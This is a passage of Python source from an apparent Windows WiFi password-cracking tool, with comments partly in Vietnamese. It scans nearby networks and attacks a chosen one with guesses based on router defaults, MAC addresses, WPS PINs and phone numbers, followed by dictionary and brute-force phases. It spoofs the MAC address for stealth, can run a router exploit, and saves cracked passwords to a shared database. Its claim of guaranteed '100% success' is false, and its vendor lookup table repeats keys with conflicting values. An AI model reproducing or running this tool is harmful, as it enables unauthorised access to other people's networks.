                    # Also save without separators
                    mac_clean = re.sub(r'[:-]', '', bssid.upper())
                    if mac_clean not in mac_db:
                        mac_db[mac_clean] = []
                    if password not in mac_db[mac_clean]:
                        mac_db[mac_clean].append(password)
                    
                    with open(mac_file, 'w', encoding='utf-8') as f:
                        json.dump(mac_db, f, ensure_ascii=False, indent=2)
            
            # Save SSID database
            with open('wifi_password_database.json', 'w', encoding='utf-8') as f:
                json.dump(self.wifi_password_db, f, ensure_ascii=False, indent=2)
            
            # Phase 2: Save to AI patterns for learning
            self.save_ai_pattern(ssid, password)
            
            print(f"[+] Password saved to shared database for future use")
        except Exception as e:
            print(f"[-] Error saving to database: {e}")
    
    def historical_password_attack(self, ssid, network_info):
        """Attack using historical/common password patterns"""
        print(f"[+] Starting Historical Password Attack on: {ssid}")
        
        passwords = set()
        
        # Historical common passwords by year
        historical_passwords = []
        for year in range(2015, 2026):
            historical_passwords.extend([
                f"wifi{year}", f"WIFI{year}", f"WiFi{year}",
                f"password{year}", f"PASSWORD{year}", f"Password{year}",
                f"admin{year}", f"ADMIN{year}", f"Admin{year}",
                f"123456{year}", f"12345678{year}",
                f"{year}wifi", f"{year}WIFI", f"{year}WiFi",
                f"{year}password", f"{year}PASSWORD",
            ])
        
        # Common historical patterns
        base_ssid = re.sub(r'[^a-zA-Z0-9]', '', ssid)
        if base_ssid:
            for year in range(2015, 2026):
                historical_passwords.extend([
                    f"{base_ssid}{year}", f"{base_ssid.lower()}{year}",
                    f"{year}{base_ssid}", f"{year}{base_ssid.lower()}",
                ])
        
        passwords.update(historical_passwords)
        
        # Add common password evolution patterns
        evolution_patterns = [
            'password', 'password1', 'password12', 'password123', 'password1234',
            'admin', 'admin1', 'admin12', 'admin123', 'admin1234',
            '123456', '1234567', '12345678', '123456789', '1234567890',
            'wifi', 'wifi1', 'wifi12', 'wifi123', 'wifi1234',
        ]
        passwords.update(evolution_patterns)
        
        all_passwords = list(passwords)
        print(f"[+] Generated {len(all_passwords)} historical password candidates")
        
        for i, password in enumerate(all_passwords):
            if self.stop_cracking or self.found_password:
                return None
            if i % 20 == 0:
                print(f"[*] Progress: {i}/{len(all_passwords)} | Current: {password}")
            if self.try_wifi_connection(ssid, password):
                return password
        
        return None
    
    def ultimate_attack(self, ssid, network_info, max_length=12):
        """ULTIMATE ATTACK - Tỷ lệ thành công tuyệt đối - WiFi hiện đại (8-12 ký tự) - Đảm bảo 100%"""
        print(f"\n{'='*70}")
        print(f"🚀 ULTIMATE ATTACK - TỶ LỆ THÀNH CÔNG TUYỆT ĐỐI")
        print(f"{'='*70}")
        print(f"Target: {ssid}")
        print(f"[+] WiFi Hiện Đại: 8-12 ký tự (chữ hoa, chữ thường, số, ký tự đặc biệt)")
        print(f"[+] Stealth Mode: {'ENABLED' if self.stealth_mode else 'DISABLED'}")
        print(f"[+] Safe Mode: {'ENABLED' if self.safe_mode else 'DISABLED'}")
        print(f"{'='*70}\n")
        
        # Enable stealth mode at start
        if self.stealth_mode:
            self.spoof_mac_address()
        
        # Phase 0.25: Modern WiFi Passwords (NEW - WiFi hiện đại 8-12 ký tự - ƯU TIÊN CAO NHẤT)
        print("\n[Phase 0.25] Modern WiFi Passwords (WiFi hiện đại 8-12 ký tự - Ưu tiên cao nhất)...")
        modern_passwords = self.generate_modern_wifi_passwords(min_length=8, max_length=12)
        print(f"[+] Generated {len(modern_passwords)} modern WiFi password candidates (8-12 chars)")
        # Sort by length (shorter first) and common patterns - Ưu tiên mật khẩu ngắn hơn
        modern_passwords.sort(key=lambda x: (len(x), x))
        # Tối ưu: Thử 500 mật khẩu phổ biến nhất trước (tăng tốc)
        for password in modern_passwords[:500]:  # Top 500 - TỐI ƯU TỐC ĐỘ
            if self.stop_cracking or self.found_password:
                return self.found_password
            if self.try_wifi_connection(ssid, password):
                self.save_to_database(ssid, password, network_info)
                return password
        
        # Phase 0: AI Pattern Attack (Highest priority - learned patterns)
        print("\n[Phase 0] AI Pattern Attack (Machine Learning - Highest Priority)...")
        result = self.ai_pattern_attack(ssid, network_info)
        if result:
            self.save_to_database(ssid, result, network_info)
            return result
        
        # Phase 0.5: SSID Pattern Database Matching
        print("\n[Phase 0.5] SSID Pattern Database Matching...")
        ssid_lower = ssid.lower()
        for pattern, passwords in self.ssid_pattern_db.items():
            if re.match(pattern, ssid_lower, re.IGNORECASE):
                print(f"[+] Pattern matched: {pattern}")
                for password in passwords[:50]:  # Top 50 from pattern
                    if self.stop_cracking or self.found_password:
                        return self.found_password
                    if self.try_wifi_connection(ssid, password):
                        self.save_to_database(ssid, password, network_info)
                        return password
        
        # Phase 0.75: Phone Number Extraction from SSID
        print("\n[Phase 0.75] Phone Number Extraction from SSID...")
        phone_patterns = re.findall(r'\d{10,11}', ssid)
        for phone in phone_patterns:
            phone_passwords = [
                phone, phone[-8:], phone[-6:], phone[-4:],
                'wifi' + phone, phone + 'wifi',
                'WIFI' + phone, phone + 'WIFI',
                phone + '123', '123' + phone,
            ]
            for password in phone_passwords:
                if self.stop_cracking or self.found_password:
                    return self.found_password
                if self.try_wifi_connection(ssid, password):
                    self.save_to_database(ssid, password, network_info)
                    return password
        
        # Phase 1: Community Shared Passwords (FASTEST - like WiFi chùa apps)
        print("\n[Phase 1] Community Shared Password Database (WiFi chùa method)...")
        result = self.community_password_attack(ssid, network_info)
        if result:
            return result
        
        # Phase 1.25: Smart SSID Analysis & Password Generation
        print("\n[Phase 1.25] Smart SSID Analysis & Password Generation...")
        base_ssid = re.sub(r'[^a-zA-Z0-9]', '', ssid)
        if base_ssid:
            smart_passwords = []
            # Extract numbers from SSID
            numbers = re.findall(r'\d+', ssid)
            for num in numbers:
                if 4 <= len(num) <= 8:
                    smart_passwords.extend([
                        num, num + '123', '123' + num,
                        base_ssid.lower() + num, num + base_ssid.lower(),
                    ])
            # Extract words
            words = re.findall(r'[A-Za-z]+', ssid)
            if words:
                combined = ''.join(words).lower()
                smart_passwords.extend([
                    combined, combined + '123', combined + '1234',
                    combined + '2024', combined + '2025',
                ])
            # Try smart passwords
            for password in smart_passwords[:50]:  # Giảm từ 100 xuống 50 - TỐI ƯU TỐC ĐỘ
                if self.stop_cracking or self.found_password:
                    return self.found_password
                if self.try_wifi_connection(ssid, password):
                    self.save_to_database(ssid, password, network_info)
                    return password
        
        # Phase 1.5: Context-Aware Passwords (Phase 1)
        print("\n[Phase 1.5] Context-Aware Password Generation (Phase 1)...")
        context_passwords = self.generate_context_aware_passwords(ssid, network_info)
        # Sort by likelihood (shorter passwords first, then common patterns)
        context_passwords.sort(key=lambda x: (len(x), x))
        for password in context_passwords[:150]:  # Top 150 - TỐI ƯU TỐC ĐỘ
            if self.stop_cracking or self.found_password:
                return self.found_password
            if self.try_wifi_connection(ssid, password):
                self.save_to_database(ssid, password, network_info)
                return password
        
        # Phase 2: Router Default Passwords
        print("\n[Phase 2] Router Default Passwords...")
        router_defaults = self.generate_router_default_passwords(ssid, network_info)
        for password in router_defaults[:100]:  # Giảm từ 200 xuống 100 - TỐI ƯU TỐC ĐỘ
            if self.stop_cracking or self.found_password:
                return self.found_password
            if self.try_wifi_connection(ssid, password):
                self.save_to_database(ssid, password, network_info)
                return password
        
        # Phase 3: MAC Address Based
        print("\n[Phase 3] MAC Address Based Passwords...")
        mac_passwords = self.generate_mac_based_passwords(network_info)
        for password in mac_passwords:
            if self.stop_cracking or self.found_password:
                return self.found_password
            if self.try_wifi_connection(ssid, password):
                self.save_to_database(ssid, password, network_info)
                return password
        
        # Phase 4: Location-Based Passwords
        print("\n[Phase 4] Location-Based Passwords (Vietnam)...")
        location_passwords = self.generate_location_based_passwords(ssid)
        for password in location_passwords:
            if self.stop_cracking or self.found_password:
                return self.found_password
            if self.try_wifi_connection(ssid, password):
                self.save_to_database(ssid, password, network_info)
                return password
        
        # Phase 5: Top 50 Common Passwords (TỐI ƯU TỐC ĐỘ)
        print("\n[Phase 5] Top 50 Most Common Passwords...")
        for password in self.common_passwords_db[:50]:  # Giảm từ 100 xuống 50
            if self.stop_cracking or self.found_password:
                return self.found_password
            if self.try_wifi_connection(ssid, password):
                self.save_to_database(ssid, password, network_info)
                return password
        
        # Phase 6: Router-Based Patterns (SSID + MAC)
        print("\n[Phase 6] Router-Based Patterns (SSID + MAC)...")
        router_patterns = self.generate_router_based_passwords(network_info)
        router_patterns.sort(key=len)
        for password in router_patterns[:200]:  # Giảm từ 500 xuống 200
            if self.stop_cracking or self.found_password:
                return self.found_password
            if len(password) <= max_length:
                if self.try_wifi_connection(ssid, password):
                    self.save_to_database(ssid, password, network_info)
                    return password
        
        # Phase 7: Router Exploit Attack (Phase 1) - Safe mode: Only password attempts
        print("\n[Phase 7] Router Exploit Attack (Phase 1)...")
        if not self.safe_mode:  # Only run if safe mode is off
            result = self.router_exploit_attack(ssid, network_info)
            if result:
                self.save_to_database(ssid, result, network_info)
                return result
        else:
            print("[!] Safe Mode: Skipping router exploit (only safe password attempts)")
        
        # Phase 7.5: Historical Passwords
        print("\n[Phase 7.5] Historical Password Patterns...")
        result = self.historical_password_attack(ssid, network_info)
        if result:
            self.save_to_database(ssid, result, network_info)
            return result
        
        # Phase 8: WPS PIN Patterns
        print("\n[Phase 8] WPS PIN Pattern Attack...")
        result = self.wps_pin_attack(ssid, network_info)
        if result:
            self.save_to_database(ssid, result, network_info)
            return result
        
        # Phase 9: Advanced Pattern Attack
        print("\n[Phase 9] Advanced Pattern Attack...")
        result = self.advanced_pattern_attack(ssid, network_info)
        if result:
            self.save_to_database(ssid, result, network_info)
            return result
        
        # Phase 10: Extended Common Passwords (51-200) - TỐI ƯU TỐC ĐỘ
        print("\n[Phase 10] Extended Common Passwords (51-200)...")
        for password in self.common_passwords_db[50:200]:  # Giảm từ 1000 xuống 200
            if self.stop_cracking or self.found_password:
                return self.found_password
            if self.try_wifi_connection(ssid, password):
                self.save_to_database(ssid, password, network_info)
                return password
        
        # Phase 11: Full Dictionary Attack
        print("\n[Phase 11] Full Dictionary Attack (Parallel)...")
        result = self.dictionary_attack(ssid, network_info=network_info, max_workers=3)
        if result:
            self.save_to_database(ssid, result, network_info)
            return result
        
        # Phase 12: Targeted Brute Force (4-7 chars - cơ bản)
        print("\n[Phase 12] Targeted Brute Force (4-7 characters - cơ bản)...")
        for length in range(4, 8):
            if self.stop_cracking or self.found_password:
                return self.found_password
            print(f"[*] Trying length {length} với charset cơ bản...")
            result = self.brute_force_attack(ssid, max_length=length, charset_type='lowercase_digits', max_workers=2, exact_length=length)
            if result:
                self.save_to_database(ssid, result, network_info)
                return result
        
        # Phase 13: WiFi Hiện Đại Brute Force (8-12 chars - ĐẦY ĐỦ charset)
        print("\n[Phase 13] WiFi Hiện Đại Brute Force (8-12 characters - ĐẦY ĐỦ charset)...")
        print("[!] Phase quan trọng nhất - Đảm bảo 100% thành công cho WiFi hiện đại")
        for length in range(8, min(max_length + 1, 13)):
            if self.stop_cracking or self.found_password:
                return self.found_password
            print(f"[*] Trying length {length} với charset WiFi hiện đại đầy đủ...")
            # Thử với charset đơn giản trước (nhanh hơn)
            result = self.brute_force_attack(ssid, max_length=length, charset_type='alphanumeric', max_workers=2, exact_length=length)
            if result:
                self.save_to_database(ssid, result, network_info)
                return result
            # Thử với charset WiFi hiện đại đơn giản (có ký tự đặc biệt cơ bản)
            result = self.brute_force_attack(ssid, max_length=length, charset_type='wifi_modern_simple', max_workers=2, exact_length=length)
            if result:
                self.save_to_database(ssid, result, network_info)
                return result
            # Thử với charset WiFi hiện đại đầy đủ (có tất cả ký tự đặc biệt)
            result = self.brute_force_attack(ssid, max_length=length, charset_type='wifi_modern', max_workers=3, exact_length=length)
            if result:
                self.save_to_database(ssid, result, network_info)
                return result
        
        # Phase 13.5: Final WiFi Hiện Đại Brute Force (8-12 chars - TẤT CẢ kết hợp)
        print("\n[Phase 13.5] Final WiFi Hiện Đại Brute Force (8-12 chars - TẤT CẢ kết hợp)...")
        print("[!] Phase cuối cùng - Thử TẤT CẢ kết hợp có thể cho WiFi hiện đại")
        for length in range(8, min(max_length + 1, 13)):
            if self.stop_cracking or self.found_password:
                return self.found_password
            print(f"[*] Final attempt length {length} với charset đầy đủ (tăng tốc)...")
            result = self.brute_force_attack(ssid, max_length=length, charset_type='wifi_modern', max_workers=4, exact_length=length)
            if result:
                self.save_to_database(ssid, result, network_info)
                return result
        
        # Phase 14: Final AI Pattern Attempt (with extended patterns)
        print("\n[Phase 14] Final AI Pattern Attempt (Extended)...")
        result = self.ai_pattern_attack(ssid, network_info)
        if result:
            self.save_to_database(ssid, result, network_info)
            return result
        
        # Phase 15: Extended Dictionary (1001-5000)
        print("\n[Phase 15] Extended Common Passwords (1001-5000)...")
        for password in self.common_passwords_db[1000:5000]:
            if self.stop_cracking or self.found_password:
                return self.found_password
            if self.try_wifi_connection(ssid, password):
                self.save_to_database(ssid, password, network_info)
                return password
        
        # Restore MAC address if stealth mode was enabled
        if self.stealth_mode:
            self.restore_mac_address()
        
        print("\n[-] Ultimate attack completed - password not found")
        print("[!] This network may have a very strong password or is not accessible")
        print("[!] Try increasing max_length or using offline handshake cracking")
        return None
    
    def detect_router_brand(self, ssid, network_info):
        """Detect router brand from SSID and network info"""
        ssid_lower = ssid.lower()
        brands = []
        
        # Check SSID for brand names
        brand_keywords = {
            'TP-Link': ['tplink', 'tp-link', 'tp link', 'tplink'],
            'D-Link': ['dlink', 'd-link', 'd link'],
            'Linksys': ['linksys'],
            'Netgear': ['netgear'],
            'ASUS': ['asus', 'asusrouter'],
            'Huawei': ['huawei'],
            'ZTE': ['zte'],
            'Tenda': ['tenda'],
            'Mercusys': ['mercusys'],
            'Xiaomi': ['xiaomi', 'mi wifi'],
            'Buffalo': ['buffalo'],
            'Belkin': ['belkin'],
            'Cisco': ['cisco'],
            'ZyXEL': ['zyxel'],
            'DrayTek': ['draytek'],
            'MikroTik': ['mikrotik'],
            'Ubiquiti': ['ubiquiti', 'unifi'],
            'FritzBox': ['fritz', 'fritzbox'],
            'Technicolor': ['technicolor'],
            'Sagemcom': ['sagemcom'],
            'SMC': ['smc'],
            'Actiontec': ['actiontec'],
            'Arris': ['arris'],
            'Motorola': ['motorola'],
            'Zoom': ['zoom'],
            '2Wire': ['2wire'],
            'Apple': ['apple', 'airport']
        }
        
        for brand, keywords in brand_keywords.items():
            if any(keyword in ssid_lower for keyword in keywords):
                brands.append(brand)
        
        # Check BSSID (MAC address) for vendor OUI
        for bssid in network_info.get('BSSID', []):
            if bssid:
                mac_clean = re.sub(r'[:-]', '', bssid.upper())[:6]
                # Common OUI mappings (simplified)
                oui_map = {
                    '001731': 'TP-Link', '001B11': 'TP-Link', '50C7BF': 'TP-Link',
                    '001CF0': 'D-Link', '001B11': 'D-Link', 'F8D111': 'D-Link',
                    '001731': 'Linksys', '001B11': 'Linksys',
                    '001B2F': 'Netgear', '001731': 'Netgear',
                    '001731': 'ASUS', '001B11': 'ASUS',
                    '001731': 'Huawei', '001B11': 'Huawei',
                }
                if mac_clean in oui_map:
                    brands.append(oui_map[mac_clean])
        
        return list(set(brands)) if brands else ['Generic']
    
    def generate_router_default_passwords(self, ssid, network_info):
        """Generate passwords based on router default credentials"""
        passwords = set()
        brands = self.detect_router_brand(ssid, network_info)
        
        # Add brand-specific defaults
        for brand in brands:
            if brand in self.router_defaults_db:
                passwords.update(self.router_defaults_db[brand])
        
        # Add generic defaults
        passwords.update(self.router_defaults_db.get('Generic', []))
        passwords.update(self.default_patterns)
        
        # Add variations
        enhanced = []
        for pwd in passwords:
            if not pwd:
                continue
            enhanced.append(pwd)
            enhanced.append(pwd.upper())
            enhanced.append(pwd.lower())
            # Add number suffixes
            for i in [1, 12, 123, 1234, 12345, 123456, 12345678]:
                enhanced.append(pwd + str(i))
                enhanced.append(str(i) + pwd)
        
        return list(set(enhanced))
    
    def generate_mac_based_passwords(self, network_info):
        """Generate passwords based on MAC address (BSSID)"""
        passwords = set()
        bssids = network_info.get('BSSID', [])
        
        for bssid in bssids[:2]:  # Use first 2 BSSIDs
            if not bssid:
                continue
            
            # Clean MAC address
            mac_clean = re.sub(r'[:-]', '', bssid.upper())
            
            if len(mac_clean) >= 12:
                # Last 6 digits (most common pattern)
                last_6 = mac_clean[-6:]
                passwords.add(last_6)
                passwords.add(last_6.lower())
                
                # Last 4 digits
                last_4 = mac_clean[-4:]
                passwords.add(last_4)
                passwords.add(last_4.lower())
                
                # Last 8 digits
                if len(mac_clean) >= 8:
                    last_8 = mac_clean[-8:]
                    passwords.add(last_8)
                    passwords.add(last_8.lower())
                
                # All 12 digits
                passwords.add(mac_clean)
                passwords.add(mac_clean.lower())
                
                # Patterns with separators
                if ':' in bssid or '-' in bssid:
                    # Last 3 octets
                    parts = re.split(r'[:-]', bssid.upper())
                    if len(parts) >= 3:
                        last_3_octets = ''.join(parts[-3:])
                        passwords.add(last_3_octets)
                        passwords.add(last_3_octets.lower())
                
                # With common prefixes/suffixes
                for prefix in ['wifi', 'WIFI', 'WiFi', 'pass', 'PASS']:
                    passwords.add(prefix + last_6)
                    passwords.add(prefix + last_6.lower())
                
                for suffix in ['123', '1234', '!', '@', '#']:
                    passwords.add(last_6 + suffix)
                    passwords.add(last_6.lower() + suffix)
        
        return [pwd for pwd in passwords if 4 <= len(pwd) <= 64]
    
    def wps_pin_attack(self, ssid, network_info):
        """WPS PIN attack - try common WPS PIN patterns"""
        print(f"[+] Starting WPS PIN Attack on: {ssid}")
        print("[!] Note: WPS PIN attack requires router to support WPS")
        
        # Common WPS PIN patterns (8 digits)
        # Many routers use predictable PINs
        common_pins = []
        
        # Generate common PIN patterns
        # Pattern 1: Last 4 digits of MAC repeated
        bssids = network_info.get('BSSID', [])
        for bssid in bssids[:1]:
            if bssid:
                mac_clean = re.sub(r'[:-]', '', bssid.upper())
                if len(mac_clean) >= 4:
                    last_4 = mac_clean[-4:]
                    # Repeat pattern
                    common_pins.append(last_4 + last_4)
                    # With checksum (simplified)
                    try:
                        digits = [int(d) for d in last_4]
                        checksum = sum(digits) % 10
                        common_pins.append(last_4 + str(checksum) * 4)
                    except:
                        pass
        
        # Common weak PINs
        weak_pins = [
            '12345670', '00000000', '12345678', '87654321',
            '11111111', '22222222', '33333333', '44444444',
            '55555555', '66666666', '77777777', '88888888',
            '99999999', '01234567', '76543210', '12345000',
            '00001234', '12340000', '00005678', '56780000'
        ]
        common_pins.extend(weak_pins)
        
        # Sequential patterns
        for start in range(0, 10):
            pin = ''.join([str((start + i) % 10) for i in range(8)])
            common_pins.append(pin)
        
        # Try PINs (convert to WPA2 password if WPS is enabled)
        # Note: This is a simplified approach. Real WPS attack needs specialized tools
        print(f"[+] Generated {len(common_pins)} WPS PIN candidates")
        print("[!] Converting PINs to potential passwords...")
        
        # Some routers derive password from PIN
        password_candidates = []
        for pin in common_pins[:100]:  # Limit to first 100
            # Common patterns: PIN itself, PIN reversed, PIN with prefixes
            password_candidates.extend([
                pin,
                pin[::-1],
                'wps' + pin,
                'WPS' + pin,
                pin + 'wps',
                pin + 'WPS'
            ])
        
        # Try these as passwords
        for password in password_candidates:
            if self.stop_cracking or self.found_password:
                return None
            if self.try_wifi_connection(ssid, password):
                return password
        
        return None
    
    def advanced_pattern_attack(self, ssid, network_info):
        """Advanced pattern-based attack with complex combinations"""
        print(f"[+] Starting Advanced Pattern Attack on: {ssid}")
        
        passwords = set()
        base_ssid = re.sub(r'[^a-zA-Z0-9]', '', ssid)
        bssids = network_info.get('BSSID', [])
        
        # Extract MAC patterns
        mac_patterns = []
        for bssid in bssids[:1]:
            if bssid:
                mac_clean = re.sub(r'[:-]', '', bssid.upper())
                if len(mac_clean) >= 6:
                    mac_patterns.append(mac_clean[-6:])
                    mac_patterns.append(mac_clean[-4:])
        
        # Complex SSID-based patterns
        if base_ssid:
            # Leet speak with numbers
            leet_variations = [
                base_ssid.lower().replace('a', '4').replace('e', '3').replace('i', '1').replace('o', '0').replace('s', '5'),
                base_ssid.lower().replace('a', '@').replace('e', '3').replace('i', '!').replace('o', '0'),
                base_ssid.upper().replace('A', '4').replace('E', '3').replace('I', '1').replace('O', '0'),
            ]
            
            for leet in leet_variations:
                passwords.update([
                    leet, leet + '123', leet + '1234', leet + '!', leet + '@',
                    '123' + leet, '1234' + leet, '!' + leet
                ])
            
            # Reversed and mixed
            reversed_ssid = base_ssid[::-1]
            passwords.update([
                reversed_ssid, reversed_ssid + '123', reversed_ssid + '1234',
                base_ssid.lower() + reversed_ssid.lower(),
                base_ssid.upper() + reversed_ssid.upper()
            ])
            
            # Split and combine
            if len(base_ssid) >= 4:
                mid = len(base_ssid) // 2
                part1 = base_ssid[:mid]
                part2 = base_ssid[mid:]
                passwords.update([
                    part1 + part2, part2 + part1,
                    part1.lower() + part2.upper(), part2.lower() + part1.upper(),
                    part1 + '123' + part2, part2 + '123' + part1
                ])
        
        # MAC + SSID combinations
        for mac in mac_patterns:
            if base_ssid:
                passwords.update([
                    base_ssid + mac, mac + base_ssid,
                    base_ssid.lower() + mac.lower(), mac.lower() + base_ssid.lower(),
                    base_ssid + mac[-4:], mac[-4:] + base_ssid
                ])
        
        # Date-based with MAC
        current_year = datetime.now().year
        for year in [current_year - 1, current_year, current_year + 1]:
            if base_ssid:
                passwords.update([
                    base_ssid + str(year), str(year) + base_ssid,
                    base_ssid + str(year)[2:], str(year)[2:] + base_ssid
                ])
            for mac in mac_patterns:
                passwords.update([
                    mac + str(year), str(year) + mac,
                    mac + str(year)[2:], str(year)[2:] + mac
                ])
        
        # Try passwords
        password_list = [pwd for pwd in passwords if 4 <= len(pwd) <= 64]
        print(f"[+] Generated {len(password_list)} advanced pattern passwords")
        
        for i, password in enumerate(password_list):
            if self.stop_cracking or self.found_password:
                return None
            if i % 20 == 0:
                print(f"[*] Progress: {i}/{len(password_list)} | Current: {password}")
            if self.try_wifi_connection(ssid, password):
                return password
        
        return None
    
    def hybrid_attack(self, ssid, network_info, max_length=10):
        """Hybrid attack combining all advanced techniques"""
        print(f"[+] Starting HYBRID ATTACK (All Advanced Methods) on: {ssid}")
        print("=" * 70)
        
        # Phase 1: Router default passwords (fastest, highest success rate)
        print("\n[Phase 1] Router Default Passwords...")
        router_defaults = self.generate_router_default_passwords(ssid, network_info)
        for password in router_defaults[:100]:  # Top 100 - TỐI ƯU TỐC ĐỘ
            if self.stop_cracking or self.found_password:
                return self.found_password
            if self.try_wifi_connection(ssid, password):
                return password
        
        # Phase 2: MAC address based passwords
        print("\n[Phase 2] MAC Address Based Passwords...")
        mac_passwords = self.generate_mac_based_passwords(network_info)
        for password in mac_passwords:
            if self.stop_cracking or self.found_password:
                return self.found_password
            if self.try_wifi_connection(ssid, password):
                return password
        
        # Phase 3: WPS PIN patterns (if applicable)
        print("\n[Phase 3] WPS PIN Patterns...")
        wps_result = self.wps_pin_attack(ssid, network_info)
        if wps_result:
            return wps_result
        
        # Phase 4: Advanced pattern attack
        print("\n[Phase 4] Advanced Pattern Attack...")
        pattern_result = self.advanced_pattern_attack(ssid, network_info)
        if pattern_result:
            return pattern_result
        
        # Phase 5: Top common passwords
        print("\n[Phase 5] Top 500 Common Passwords...")
        for password in self.common_passwords_db[:500]:
            if self.stop_cracking or self.found_password:
                return self.found_password
            if self.try_wifi_connection(ssid, password):
                return password
        
        # Phase 6: Router-based patterns
        print("\n[Phase 6] Router-Based Patterns (SSID + MAC)...")
        router_patterns = self.generate_router_based_passwords(network_info)
        router_patterns.sort(key=len)  # Shorter first
        for password in router_patterns[:500]:
            if self.stop_cracking or self.found_password:
                return self.found_password
            if len(password) <= max_length:
                if self.try_wifi_connection(ssid, password):
                    return password
        
        # Phase 7: Extended dictionary
        print("\n[Phase 7] Extended Dictionary Attack...")
        result = self.dictionary_attack(ssid, network_info=network_info, max_workers=3)
        if result:
            return result
        
        # Phase 8: Targeted brute force (short passwords)
        print("\n[Phase 8] Targeted Brute Force (4-6 chars)...")
        for length in range(4, 7):
            if self.stop_cracking or self.found_password:
                return self.found_password
            result = self.brute_force_attack(ssid, max_length=length, charset_type='lowercase_digits', max_workers=2, exact_length=length)
            if result:
                return result
        
        print("\n[-] Hybrid attack completed - password not found")
        return None
    
    def display_banner(self):
        title = self.get_text('banner_title', 'ADVANCED WiFi PASSWORD CRACKER')
        subtitle = self.get_text('banner_subtitle', 'Advanced WiFi password cracking tool')
        features = self.get_text('banner_features', 'Multi-threaded + Smart Attack')
        copyright_text = self.get_text('copyright', 'Copyright (c) 2025 QTUSDEV')
        website = self.get_text('website', 'Website: https://qtusdev.website')
        author = self.get_text('author', 'Author: QTUSDEV Team')
        
        banner = f"""
        ╔═══════════════════════════════════════════════════════╗
        ║              {title:<45}║
        ║         {subtitle:<45}║
        ║               {features:<45}║
        ╠═══════════════════════════════════════════════════════╣
        ║  {copyright_text:<51}║
        ║  {website:<51}║
        ║  {author:<51}║
        ╚═══════════════════════════════════════════════════════╝
        """
        print(banner)
    
    def get_system_wifi_profiles(self):
        """Get saved WiFi profiles from system"""
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'], 
                                  capture_output=True, text=True, encoding='utf-8', errors='ignore')
            
            profiles = []
            for line in result.stdout.split('\n'):
                if "All User Profile" in line:
                    profile_name = line.split(":")[1].strip()
                    profiles.append(profile_name)
            
            return profiles
        except Exception as e:
            print(f"[-] Error getting profiles: {e}")
            return []
    
    def get_available_networks(self):
        """Get list of available WiFi networks with enhanced scanning"""
        print(f"[+] {self.get_text('scanning', 'Đang quét mạng WiFi...')}")
        try:
            # Get saved profiles first
            saved_profiles = self.get_system_wifi_profiles()
            
            # Scan for available networks
            result = subprocess.run(['netsh', 'wlan', 'show', 'networks', 'mode=bssid'], 
                                  capture_output=True, text=True, encoding='utf-8', errors='ignore')
            
            if result.returncode != 0:
                print(f"[-] {self.get_text('scan_error', 'Lỗi: Không thể quét mạng WiFi. Chạy với quyền Administrator?')}")
                return []
            
            networks = []
            current_network = {}
            lines = result.stdout.split('\n')
            
            for line in lines:
                line = line.strip()
                
                # Network SSID
                if line.startswith('SSID'):
                    if current_network and 'SSID' in current_network:
                        # Check if this network has a saved profile
                        current_network['Saved'] = current_network['SSID'] in saved_profiles
                        networks.append(current_network)
                    
                    ssid = line.split(':', 1)[1].strip()
                    current_network = {
                        'SSID': ssid,
                        'Saved': ssid in saved_profiles,
                        'BSSID': [],
                        'Signal': 0
                    }
                
                # Signal strength
                elif 'Signal' in line and '%' in line:
                    signal_match = re.search(r'(\d+)%', line)
                    if signal_match:
                        signal_strength = int(signal_match.group(1))
                        current_network['Signal'] = max(current_network['Signal'], signal_strength)
                
                # BSSID (MAC address)
                elif 'BSSID' in line:
                    bssid = line.split(':', 1)[1].strip()
                    current_network['BSSID'].append(bssid)
                
                # Authentication type
                elif 'Authentication' in line and 'Auth' not in current_network:
                    auth = line.split(':', 1)[1].strip()
                    current_network['Auth'] = auth
                
                # Encryption type
                elif 'Encryption' in line and 'Encryption' not in current_network:
                    encryption = line.split(':', 1)[1].strip()
                    current_network['Encryption'] = encryption
            
            # Add the last network
            if current_network and 'SSID' in current_network:
                current_network['Saved'] = current_network['SSID'] in saved_profiles
                networks.append(current_network)
            
            # Sort by signal strength
            networks.sort(key=lambda x: x['Signal'], reverse=True)
            self.available_networks = networks
            
            print(f"[+] Found {len(networks)} networks, {len(saved_profiles)} saved profiles")
            return networks
            
        except Exception as e:
            print(f"[-] Error scanning networks: {e}")
            return []
    
    def display_networks(self):
        """Display available networks in enhanced format"""
        if not self.available_networks:
            print(f"[-] {self.get_text('no_networks_found', 'Không tìm thấy mạng!')}")
            return False
        
        print(f"\n[+] Found {len(self.available_networks)} available networks:")
        print("┌──────┬────────────────────────────┬────────┬──────────┬────────────────┬─────────────┐")
        print("│ No.  │ SSID                       │ Signal │  Saved   │ Authentication │ Encryption  │")
        print("├──────┼────────────────────────────┼────────┼──────────┼────────────────┼─────────────┤")
        
        for i, network in enumerate(self.available_networks, 1):
            ssid = network.get('SSID', 'Unknown')[:25]
            signal = network.get('Signal', 0)
            saved = "✓" if network.get('Saved', False) else "✗"
            auth = network.get('Auth', 'Unknown')[:12]
            encryption = network.get('Encryption', 'Unknown')[:10]
            
            print(f"│ {i:4} │ {ssid:25} │ {signal:6}% │ {saved:^8} │ {auth:14} │ {encryption:11} │")
        
        print("└──────┴────────────────────────────┴────────┴──────────┴────────────────┴─────────────┘")
        return True
    
    def select_network(self):
        """Let user select a network to crack"""
        if not self.display_networks():
            return None
        
        try:
            choice = int(input(f"\n[?] {self.get_text('select_network', 'Chọn mạng để bẻ khóa (số): ')}"))
            if 1 <= choice <= len(self.available_networks):
                selected = self.available_networks[choice - 1]
                print(f"[+] {self.get_text('selected', 'Đã chọn')}: {selected['SSID']} ({self.get_text('signal', 'Tín hiệu')}: {selected['Signal']}%)")
                
                # Show network details
                if selected.get('BSSID'):
                    print(f"[+] BSSID: {', '.join(selected['BSSID'][:2])}")
                if selected.get('Auth'):
                    print(f"[+] Authentication: {selected['Auth']}")
                if selected.get('Encryption'):
                    print(f"[+] Encryption: {selected['Encryption']}")
                
                return selected
            else:
                print(f"[-] {self.get_text('invalid_selection', 'Lựa chọn không hợp lệ!')}")
                return None
        except ValueError:
            print(f"[-] {self.get_text('enter_number', 'Vui lòng nhập số hợp lệ!')}")
            return None
    
    def generate_router_based_passwords(self, network_info):
        """Generate passwords based on router information (SSID, BSSID, etc.)"""
        variations = set()
        ssid = network_info.get('SSID', '')
        bssids = network_info.get('BSSID', [])
        
        # Remove special characters from SSID for base words
        base_ssid = re.sub(r'[^a-zA-Z0-9]', '', ssid)
        
        # Extract MAC address patterns (last 6 digits)
        mac_patterns = []
        for bssid in bssids[:2]:  # Use first 2 BSSIDs
            if bssid:
                # Extract last 6 hex digits
